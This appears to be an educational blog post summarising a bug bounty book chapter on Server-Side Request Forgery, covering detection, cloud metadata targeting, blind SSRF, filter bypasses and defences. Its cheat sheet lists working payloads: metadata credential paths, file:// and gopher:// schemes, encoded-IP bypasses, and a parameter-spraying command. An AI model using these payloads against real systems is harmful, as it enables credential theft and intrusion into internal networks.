---
mermaid: true
title: "Bug Bounty Bootcamp: Part 13 - Server-Side Request Forgery (SSRF)"
date: 2026-12-27 09:00:00 +0200
categories: [Cyber Security, Web Security]
tags: [bug-bounty, bug-bounty-bootcamp, ssrf, cloud-metadata, blind-ssrf, web-security, imds, vickie-li]
description: "Making the server fetch on your behalf. A study guide built from Chapter 13 of Vickie Li's Bug Bounty Bootcamp: what SSRF is, finding URL-fetching features, hitting internal services and cloud metadata endpoints, exploiting blind SSRF with out-of-band channels, bypassing allowlists and IP filters, escalating to RCE and credential theft, and the defenses — allowlists, metadata hardening and network segmentation. Expanded with diagrams and hands-on practice."
image:
  path: /assets/images/posts/bug-bounty-bootcamp/part-13-cover.png
  alt: "Bug Bounty Bootcamp Part 13 - Server-Side Request Forgery (SSRF)"
series: "Bug Bounty Bootcamp"
toc: true
---

**Server-Side Request Forgery (SSRF)** turns the application server into your proxy: you supply a URL, the server fetches it, and suddenly you can reach things *the server* can but *you* can't — internal admin panels, databases, and especially **cloud metadata endpoints** that hand out credentials. This part covers how to find URL-fetching features, reach internal and metadata services, exploit **blind SSRF** via out-of-band channels, bypass allowlists and IP filters, escalate to credential theft and RCE, and the defenses that contain it.

---

> **About this series.** I bought my own copy of *Bug Bounty Bootcamp* by Vickie Li (No Starch Press) and wrote these notes in my own words while studying it — a free, independent summary I'm sharing in the hope it helps someone getting into bug bounty. It is **not** a substitute for the book, which goes much deeper: if these notes help you, [buy a copy](https://nostarch.com/bug-bounty-bootcamp) and support the author. Everything here is for education and **authorized** testing only — test only systems you own or have explicit permission to test.
{: .prompt-info }

## Key Takeaways

- **SSRF** lets an attacker make the server send HTTP(S) (or other) requests to a destination the attacker chooses.
- Its power comes from the server's **network position**: it can reach internal hosts, `localhost` services, and **cloud metadata** endpoints behind the firewall.
- The highest-impact target is the **cloud metadata service** (`169.254.169.254`), which can leak **temporary IAM credentials**.
- **Blind SSRF** (no response returned) is still exploitable via **out-of-band** detection (DNS/HTTP callbacks) and timing.
- **Allowlists and IP filters are bypassable** — alternate IP encodings, DNS rebinding, redirects, `[::]`, and `0.0.0.0` are classic tricks.
- Escalation: **internal service access, credential theft, metadata-to-cloud-takeover, and sometimes RCE**.
- Defenses: **strict allowlists**, **disable unused URL schemes/redirects**, **harden/disable metadata (IMDSv2)**, and **network segmentation**.

---

## What is SSRF?

Many apps fetch URLs on the server side: webhook callbacks, "import from URL," link previews, PDF/image generation from a URL, SSO metadata fetches, avatar-by-URL. If the destination is attacker-controlled and unvalidated, the attacker decides where the server connects — including places unreachable from the internet.

```mermaid
flowchart LR
    A["Attacker supplies URL"] --> APP["Server fetches it"]
    APP --> EXT["External site (intended)"]
    APP --> INT["Internal host / localhost<br/>(unintended)"]
    APP --> META["Cloud metadata<br/>169.254.169.254"]
    META --> CRED["IAM credentials leak"]
```

The server's trust and network reach become the attacker's. That's why SSRF often ranks among the most severe web bugs in cloud environments.

---

## How do you find SSRF?

Look for any feature where a **URL or host is part of the input**, directly or indirectly:

- Obvious: `url=`, `uri=`, `image_url=`, `callback=`, `webhook=`, `feed=`, `dest=`, `proxy=`.
- Less obvious: file imports, PDF/screenshot generators, XML/SVG parsers (XXE → SSRF), SSO/OIDC discovery URLs, `Host`/`Referer`-driven fetches, and anything that "previews" a link.

```mermaid
flowchart TD
    REC["Recon: find URL-fetching features"] --> POINT["Point the fetch at a host you control"]
    POINT --> SEE{"Do you get a callback / response?"}
    SEE -->|"Response returned"| INBAND["In-band SSRF"]
    SEE -->|"Only callback, no body"| BLIND["Blind SSRF (use OOB)"]
    INBAND --> INTERNAL["Target internal + metadata"]
    BLIND --> INTERNAL
```

Point the fetch first at a server you control (or a Burp Collaborator host). If the server connects, you have SSRF — then pivot to internal targets.

---

## What do you target with SSRF?

```mermaid
flowchart LR
    SSRF["SSRF primitive"] --> LOOP["127.0.0.1 / localhost<br/>admin + debug services"]
    SSRF --> INT["Internal RFC1918 ranges<br/>10/172.16/192.168"]
    SSRF --> META["169.254.169.254 metadata"]
    META --> AWS["AWS IAM creds (IMDSv1)"]
    META --> GCP["GCP/Azure metadata tokens"]
    LOOP --> ADMIN["Unauthenticated internal panels"]
    INT --> DB["Internal DBs / caches / queues"]
```

- **Loopback/localhost** — internal admin consoles, debug endpoints, and services bound only to `127.0.0.1`.
- **Internal network ranges** — `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16` hosts: databases, dashboards, queues.
- **Cloud metadata** — `http://169.254.169.254/...`. On AWS with IMDSv1, the security-credentials path returns **temporary IAM keys**; GCP/Azure have analogous token endpoints. These can be the crown jewels.
- **Other schemes** — `file://` (read local files), `gopher://` (craft arbitrary TCP payloads to internal services → sometimes RCE), `dict://`, depending on the fetch library.

> **Metadata is the prize in the cloud.** A single SSRF that reaches `169.254.169.254` on an IMDSv1 host can return IAM credentials, which an attacker then uses against the cloud account's API — turning a web bug into infrastructure compromise. Test for it, and report it as critical.
{: .prompt-info }

---

## How do you exploit blind SSRF?

Sometimes the server makes the request but never returns the response to you. You can still prove and often exploit it:

- **Out-of-band detection** — point the fetch at a **Burp Collaborator** (or your own DNS/HTTP logger). A DNS lookup or HTTP hit confirms the server reached out, even blind.
- **Timing oracles** — differences in response time can reveal whether an internal host/port is open.
- **Side effects** — if the fetched content influences later output (a generated PDF, a cached preview), data may leak indirectly.
- **Gopher/redirect chaining** — even blind, you may be able to send a crafted request to an internal service that performs an action.

```mermaid
flowchart LR
    B["Blind SSRF"] --> OOB["Point at Collaborator (DNS+HTTP)"]
    OOB --> HIT{"Callback received?"}
    HIT -->|"Yes"| CONF["Confirmed; map internal via timing"]
    HIT -->|"No"| BYP["Try scheme/redirect/encoding bypass"]
    BYP --> OOB
```

---

## How do you bypass allowlists and IP filters?

Defenders often blocklist internal IPs or allowlist hosts naively. Bypasses:

| Filter | Bypass |
| --- | --- |
| Blocks `127.0.0.1` | `localhost`, `0.0.0.0`, `0`, `127.1`, `[::1]`, `2130706433` (decimal), `0x7f000001` (hex), `017700000001` (octal) |
| Blocks `169.254.169.254` | Alternate encodings as above; `[::ffff:169.254.169.254]` |
| Allowlist by hostname | **DNS rebinding** (TTL 0: resolve to allowed IP then to internal), attacker domain that resolves internal |
| Validates URL then fetches | **TOCTOU/redirect**: allowed URL responds `302` to an internal target (if redirects are followed) |
| Blocks `http`/`https` only | Try `file://`, `gopher://`, `dict://` if the library supports them |
| Checks only the host substring | Use `@` userinfo or embed allowed host in path |

The theme mirrors open redirects and SSRF filters generally: the server's URL parsing and DNS resolution can be made to disagree with its own validation.

> **Redirects are an SSRF bypass.** If the app validates your URL but then **follows redirects**, point it at a benign allowed host that `302`s to `169.254.169.254` or an internal service. Always check whether redirect-following is enabled.
{: .prompt-tip }

---

## How is SSRF prevented?

```mermaid
flowchart TD
    REQ["Server-side fetch request"] --> ALLOW["Strict destination allowlist<br/>(exact hosts, resolved IP checked)"]
    REQ --> NOSCHEME["Disable unused schemes<br/>(file/gopher/dict) + no redirects"]
    REQ --> META["Harden metadata: IMDSv2,<br/>or block 169.254.169.254"]
    REQ --> SEG["Network segmentation /<br/>egress firewall"]
    ALLOW --> SAFE["Only intended destinations reachable"]
    NOSCHEME --> SAFE
    META --> SAFE
    SEG --> SAFE
```

- **Allowlist destinations** — validate the **resolved IP** (not just the hostname) against an allowlist, and re-check after redirects.
- **Restrict schemes and redirects** — allow only `http(s)`, and don't follow redirects to new hosts.
- **Harden cloud metadata** — require **IMDSv2** (session-token) on AWS and block direct access to `169.254.169.254` from app workloads.
- **Segment the network** — egress firewalls so app servers can't reach internal admin services or metadata at all.

---

## Tools of the Trade

| Tool | Role |
| --- | --- |
| **Burp Collaborator / interactsh** | Out-of-band detection — the core of blind SSRF |
| **SSRFmap** | Automates SSRF exploitation modules (metadata, port scan, file read) |
| **Gopherus** | Crafts `gopher://` payloads to hit internal Redis/MySQL/SMTP/FastCGI |
| **gf / qsreplace** | Mine and spray URL-like params from the corpus |
| **nuclei** (`ssrf` templates) | Templated SSRF + metadata-endpoint checks |
| **Burp Repeater** | Hand-tune bypasses (encodings, redirects, schemes) |

```mermaid
flowchart LR
    C["URL-ish params + features"] --> OOB["Point at interactsh"]
    OOB --> HIT{"Callback?"}
    HIT -->|"Yes"| INT["SSRFmap: internal + metadata"]
    HIT -->|"No"| BYP["Bypass: encodings / redirect / scheme"]
    BYP --> OOB
    INT --> META["169.254.169.254 -> IAM creds"]
    INT --> GOPH["Gopherus: gopher:// to internal Redis/MySQL"]
    META --> CRIT["Critical: cloud takeover (confirm only)"]
```

> **interactsh is your eyes for blind SSRF.** Register a payload domain, drop it into every URL-ish input, and watch for DNS/HTTP callbacks. A single DNS lookup from the server's IP confirms SSRF even when nothing is reflected — then you escalate toward internal services and metadata.
{: .prompt-tip }

---

## Command & Payload Cheat Sheet

Detection sweep (spray an OOB host across URL params):

```bash
cat urls.txt | gf ssrf | qsreplace 'http://PAYLOAD.oast.fun' | \
  httpx -silent -mc 200,301,302,403,500
# watch your interactsh client for DNS/HTTP callbacks
```

Target payloads once SSRF is confirmed:

```
# loopback / internal
http://127.0.0.1:80/           http://localhost/admin
http://169.254.169.254/latest/meta-data/iam/security-credentials/   # AWS IMDSv1
http://metadata.google.internal/computeMetadata/v1/   # GCP (needs Metadata-Flavor: Google)
http://169.254.169.254/metadata/instance?api-version=2021-02-01      # Azure

# other schemes
file:///etc/passwd
dict://127.0.0.1:6379/info
gopher://127.0.0.1:6379/_<redis-payload>   # craft with Gopherus
```

IP/filter bypasses (when internal IPs are blocklisted):

```
http://2130706433/            # 127.0.0.1 in decimal
http://0x7f000001/            # hex
http://017700000001/          # octal
http://127.1/                 http://0/
http://[::1]/   http://[::ffff:169.254.169.254]/
http://127.0.0.1.nip.io/      # DNS that resolves to loopback
# redirect bypass: allowed host that 302s to the real target
http://allowed.target.com/redirect?to=http://169.254.169.254/
```

Automated exploitation (lab / in-scope only):

```bash
python3 ssrfmap.py -r request.txt -p url -m readfiles,portscan,aws   # module-driven
```

---

## Good Practice and Common Pitfalls

- **Test every URL-ish feature**, including indirect ones (XXE, SVG, SSO discovery, link previews).
- **Always try metadata** in cloud-hosted targets — it's the difference between medium and critical.
- **Use out-of-band channels** so blind SSRF doesn't look like a dead end.
- **Validate on the resolved IP and after redirects** when reasoning about defenses — hostname checks alone are weak.
- **Be careful with internal actions** — reading metadata/creds is enough to prove impact; don't actually use leaked cloud credentials against the account beyond what's needed to confirm, and follow the program's rules.
- **Report the chain** — SSRF → metadata → IAM creds → cloud access is a single critical story.

---

## Hands-On Practice

- Complete PortSwigger Academy **SSRF** labs: basic internal access, blind SSRF with out-of-band detection, and filter bypass.
- Point a URL-fetch feature at a **Collaborator** host and confirm the DNS/HTTP callback for blind SSRF.
- In a cloud lab, reach a mock **metadata** endpoint and retrieve a credentials document (then stop — don't misuse real creds).
- Defeat an IP blocklist using decimal/hex/octal encodings and `[::1]`, and a hostname allowlist using a redirect to an internal target.
- Harden a test fetcher with a resolved-IP allowlist and no-redirect policy, and verify your bypasses fail.

---

## Frequently Asked Questions

**What makes SSRF so dangerous compared to other web bugs?**  
Its power comes from the server's network position, not from the input itself. The application server usually sits behind the firewall and can reach things the internet can't: internal admin panels, databases, and cloud metadata services. By making the server fetch a URL you choose, you borrow that reach. In cloud environments a single SSRF can retrieve temporary IAM credentials and pivot into full account compromise, which is why it's frequently rated critical.

**What is the cloud metadata endpoint and why do attackers target it?**  
It's a link-local service (commonly `169.254.169.254`) that cloud instances query for configuration and, crucially, for temporary credentials tied to the instance's IAM role. On AWS with the older IMDSv1, an SSRF can read the security-credentials path and obtain working keys; GCP and Azure expose analogous token endpoints. Those credentials let an attacker call the cloud provider's APIs as the instance, turning a web vulnerability into infrastructure access.

**How do I exploit SSRF when the response isn't returned to me (blind SSRF)?**  
Use out-of-band channels. Point the server's fetch at a Burp Collaborator or your own DNS/HTTP logger; a callback proves the server reached out even though you see no body. From there, timing differences can reveal which internal hosts and ports are open, side effects (generated PDFs, cached previews) can leak data indirectly, and gopher/redirect chaining can still send crafted requests to internal services. Blind doesn't mean dead-end.

**The app validates my URL before fetching it. How do allowlist bypasses work?**  
They exploit disagreements between validation and the actual fetch. Alternate IP encodings (decimal, hex, octal, `127.1`, `[::1]`) slip past blocklists that match specific strings. DNS rebinding makes a hostname resolve to an allowed IP during validation and an internal IP at fetch time. And if the app validates the URL but then follows redirects, a benign allowed host can `302` the server straight to an internal target or the metadata endpoint. Validating only the hostname, not the resolved IP after redirects, is the common weakness.

**How is SSRF properly prevented?**  
Validate the resolved destination IP (not just the hostname) against a strict allowlist, and re-validate after any redirect. Permit only the schemes you need (usually just HTTP/S) and don't follow cross-host redirects. Harden cloud metadata by requiring IMDSv2 and blocking workload access to `169.254.169.254`. Finally, segment the network with egress controls so application servers simply can't reach internal admin services or the metadata endpoint, limiting the blast radius if validation is ever bypassed.

---

## Related

- **[Part 12: Race Conditions](/posts/bug-bounty-bootcamp-part-12-race-conditions/)** — the previous part.
- **[Part 7: Open Redirects](/posts/bug-bounty-bootcamp-part-7-open-redirects/)** — redirects are a core SSRF filter-bypass technique.
- **[Part 15: XML External Entity (XXE)](/posts/bug-bounty-bootcamp-part-15-xml-external-entity-xxe/)** — a common path *to* SSRF via XML parsers.

---

## References

* [Bug Bounty Bootcamp — Vickie Li (No Starch Press)](https://nostarch.com/bug-bounty-bootcamp) — the book this series is built from.
* [HackTricks — SSRF](https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery) — bypasses, schemes and cloud metadata paths.
* [PayloadsAllTheThings — Server Side Request Forgery](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery)
* [PortSwigger — SSRF labs](https://portswigger.net/web-security/all-labs#server-side-request-forgery-ssrf)
* [HackerOne Hacktivity](https://hackerone.com/hacktivity) — disclosed SSRF-to-metadata/cloud reports.
* [OWASP — Server Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
* [PortSwigger — SSRF](https://portswigger.net/web-security/ssrf)
* [AWS — Use IMDSv2](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)
* [CWE-918: Server-Side Request Forgery](https://cwe.mitre.org/data/definitions/918.html)

---

SSRF makes the server fetch for you. The next bug makes the server *rebuild attacker-controlled objects*: **Insecure Deserialization**, where feeding crafted serialized data to a trusting parser can lead straight to remote code execution.
